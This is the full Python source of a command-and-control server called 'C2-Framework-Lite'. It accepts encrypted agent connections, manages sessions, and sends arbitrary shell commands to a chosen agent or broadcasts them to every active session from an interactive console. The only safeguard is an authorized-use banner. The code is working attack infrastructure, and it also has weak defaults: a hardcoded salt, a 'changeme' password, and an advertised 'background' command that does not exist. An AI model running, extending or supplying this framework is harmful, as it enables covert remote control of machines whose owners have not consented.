#!/usr/bin/env python3
"""
C2-Framework-Lite — Minimal Command & Control Framework
========================================================
WARNING: This software is for AUTHORIZED USE ONLY.
Unauthorized access to systems using this framework is illegal.
The author assumes NO LIABILITY for misuse.

Server component: AES-encrypted listener with session management.
"""

import json
import logging
import socket
import threading
import uuid
from typing import Any, Callable, Dict, List, Optional

from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import base64

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("C2Server")


# ╔══════════════════════════════════════════════════════════════╗
# ║                      CRYPTO UTILITIES                       ║
# ╚══════════════════════════════════════════════════════════════╝

def derive_key(password: str, salt: Optional[bytes] = None) -> tuple:
    """Derive a Fernet-compatible AES key from a password using PBKDF2."""
    if salt is None:
        salt = b"C2FLITE_SALT_2026"
    kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=480000)
    key = base64.urlsafe_b64encode(kdf.derive(password.encode()))
    return Fernet(key), salt


def encrypt_message(fernet: Fernet, plaintext: str) -> str:
    """Encrypt a plaintext string and return a base64-encoded ciphertext."""
    return fernet.encrypt(plaintext.encode()).decode()


def decrypt_message(fernet: Fernet, ciphertext: str) -> str:
    """Decrypt a base64-encoded ciphertext and return the plaintext string."""
    return fernet.decrypt(ciphertext.encode()).decode()


# ╔══════════════════════════════════════════════════════════════╗
# ║                      SESSION MANAGER                        ║
# ╚══════════════════════════════════════════════════════════════╝

class Session:
    """Represents a single agent session connected to the C2 server."""

    def __init__(self, session_id: str, host: str, port: int, conn: socket.socket, fernet: Fernet):
        self.session_id = session_id
        self.host = host
        self.port = port
        self.conn = conn
        self.fernet = fernet
        self.active = True
        self.metadata: Dict[str, Any] = {}

    def __repr__(self) -> str:
        return f"Session(id={self.session_id}, host={self.host}:{self.port}, active={self.active})"


class SessionManager:
    """Manages all active agent sessions."""

    def __init__(self):
        self._sessions: Dict[str, Session] = {}

    def add(self, session: Session) -> None:
        self._sessions[session.session_id] = session

    def remove(self, session_id: str) -> Optional[Session]:
        return self._sessions.pop(session_id, None)

    def get(self, session_id: str) -> Optional[Session]:
        return self._sessions.get(session_id)

    def list_active(self) -> List[Session]:
        return [s for s in self._sessions.values() if s.active]

    def list_all(self) -> List[Session]:
        return list(self._sessions.values())

    def count(self) -> int:
        return len(self._sessions)


# ╔══════════════════════════════════════════════════════════════╗
# ║                      C2 SERVER                              ║
# ╚══════════════════════════════════════════════════════════════╝

class C2Server:
    """
    Lightweight C2 listener that accepts AES-encrypted connections,
    manages sessions, and dispatches commands.

    Usage:
        server = C2Server(host="0.0.0.0", port=4443, password="changeme")
        server.start()
    """

    def __init__(self, host: str = "0.0.0.0", port: int = 4443, password: str = "changeme"):
        self.host = host
        self.port = port
        self.password = password
        self.fernet, self.salt = derive_key(password)
        self.session_manager = SessionManager()
        self._server_socket: Optional[socket.socket] = None
        self._running = False
        self._accept_thread: Optional[threading.Thread] = None
        self._lock = threading.Lock()

    # ── Server Lifecycle ──────────────────────────────────────

    def start(self) -> None:
        """Start the C2 listener in a background thread."""
        self._server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server_socket.bind((self.host, self.port))
        self._server_socket.listen(10)
        self._server_socket.settimeout(2.0)
        self._running = True
        self._accept_thread = threading.Thread(target=self._accept_loop, daemon=True)
        self._accept_thread.start()
        log.warning("C2 SERVER STARTED on %s:%s — AUTHORIZED USE ONLY", self.host, self.port)

    def stop(self) -> None:
        """Gracefully stop the C2 listener."""
        self._running = False
        if self._server_socket:
            try:
                self._server_socket.close()
            except OSError:
                pass
        # Close all active sessions
        for session in self.session_manager.list_all():
            self._close_session(session)
        log.warning("C2 SERVER STOPPED")

    def _close_session(self, session: Session) -> None:
        try:
            session.conn.close()
        except OSError:
            pass
        session.active = False

    # ── Connection Handling ───────────────────────────────────

    def _accept_loop(self) -> None:
        """Background loop accepting incoming agent connections."""
        while self._running:
            try:
                conn, addr = self._server_socket.accept()
                log.info("Incoming connection from %s:%s", *addr)
                threading.Thread(target=self._handle_agent, args=(conn, addr), daemon=True).start()
            except socket.timeout:
                continue
            except OSError:
                if self._running:
                    log.exception("Socket error in accept loop")
                break

    def _handle_agent(self, conn: socket.socket, addr: tuple) -> None:
        """Handle a single agent connection: register session."""
        try:
            # Perform encrypted handshake
            challenge = encrypt_message(self.fernet, "C2_HANDSHAKE")
            self._send(conn, challenge)
            response = self._recv(conn)
            decrypted = decrypt_message(self.fernet, response)
            if decrypted != "C2_ACK":
                log.warning("Handshake failed from %s:%s — bad response", *addr)
                conn.close()
                return

            session_id = str(uuid.uuid4())
            session = Session(session_id, addr[0], addr[1], conn, self.fernet)
            with self._lock:
                self.session_manager.add(session)
            log.info("Session %s established from %s:%s", session_id, *addr)
        except Exception as exc:
            log.error("Failed to handle agent %s:%s: %s", *addr, exc)
            try:
                conn.close()
            except OSError:
                pass

    # ── Command Dispatch ──────────────────────────────────────

    def send_command(self, session_id: str, command: str) -> Optional[str]:
        """
        Send an encrypted command to an agent session and return its output.

        Args:
            session_id: Target session UUID.
            command: Shell command to execute.

        Returns:
            Command output as string, or None if session not found / error.
        """
        session = self.session_manager.get(session_id)
        if not session or not session.active:
            log.warning("Session %s not found or inactive", session_id)
            return None

        try:
            encrypted_cmd = encrypt_message(session.fernet, command)
            self._send(session.conn, encrypted_cmd)
            encrypted_output = self._recv(session.conn)
            return decrypt_message(session.fernet, encrypted_output)
        except Exception as exc:
            log.error("Command dispatch to %s failed: %s", session_id, exc)
            session.active = False
            return None

    def broadcast_command(self, command: str) -> Dict[str, str]:
        """Send a command to all active sessions. Returns {session_id: output}."""
        results: Dict[str, str] = {}
        for session in self.session_manager.list_active():
            output = self.send_command(session.session_id, command)
            if output is not None:
                results[session.session_id] = output
        return results

    # ── Socket I/O Helpers ────────────────────────────────────

    @staticmethod
    def _send(conn: socket.socket, data: str) -> None:
        payload = (data + "\n").encode()
        conn.sendall(payload)

    @staticmethod
    def _recv(conn: socket.socket) -> str:
        buf = []
        while True:
            ch = conn.recv(1)
            if not ch or ch == b"\n":
                break
            buf.append(ch)
        return b"".join(buf).decode()


# ╔══════════════════════════════════════════════════════════════╗
# ║                      CLI ENTRY POINT                        ║
# ╚══════════════════════════════════════════════════════════════╝

def main() -> None:
    """Interactive console for the C2 server."""
    import sys

    print("╔═══════════════════════════════════════════════════╗")
    print("║       C2-Framework-Lite — Server Console         ║")
    print("║       AUTHORIZED USE ONLY — 18 U.S.C. § 1030     ║")
    print("╚═══════════════════════════════════════════════════╝")

    host = input("Listen host [0.0.0.0]: ").strip() or "0.0.0.0"
    port_str = input("Listen port [4443]: ").strip() or "4443"
    port = int(port_str)
    password = input("Encryption password: ").strip() or "changeme"

    server = C2Server(host=host, port=port, password=password)
    server.start()

    print(f"\n[+] Server listening on {host}:{port}")
    print("[+] Commands: list | interact <id> | background <cmd> | broadcast <cmd> | exit\n")

    try:
        while True:
            cmd_line = input("c2> ").strip()
            if not cmd_line:
                continue
            parts = cmd_line.split(maxsplit=1)
            action = parts[0].lower()

            if action == "exit":
                break
            elif action == "list":
                sessions = server.session_manager.list_all()
                if not sessions:
                    print("[*] No sessions.")
                else:
                    for s in sessions:
                        status = "ACTIVE" if s.active else "INACTIVE"
                        print(f"  {s.session_id[:8]}  {s.host}:{s.port}  {status}")
            elif action == "interact" and len(parts) > 1:
                session_id = parts[1]
                session = server.session_manager.get(session_id)
                if not session:
                    print(f"[-] Session {session_id} not found.")
                    continue
                print(f"[*] Interacting with {session_id} (Ctrl+D to return)")
                while True:
                    try:
                        cmd = input(f"c2/{session_id[:8]}> ").strip()
                        if not cmd:
                            continue
                        if cmd.lower() == "back":
                            break
                        output = server.send_command(session_id, cmd)
                        print(output if output is not None else "[-] No response")
                    except (EOFError, KeyboardInterrupt):
                        print()
                        break
            elif action == "broadcast" and len(parts) > 1:
                results = server.broadcast_command(parts[1])
                for sid, out in results.items():
                    print(f"[{sid[:8]}]\n{out}")
            else:
                print("[*] Available: list | interact <id> | broadcast <cmd> | exit")
    except KeyboardInterrupt:
        print()
    finally:
        server.stop()


if __name__ == "__main__":
    main()
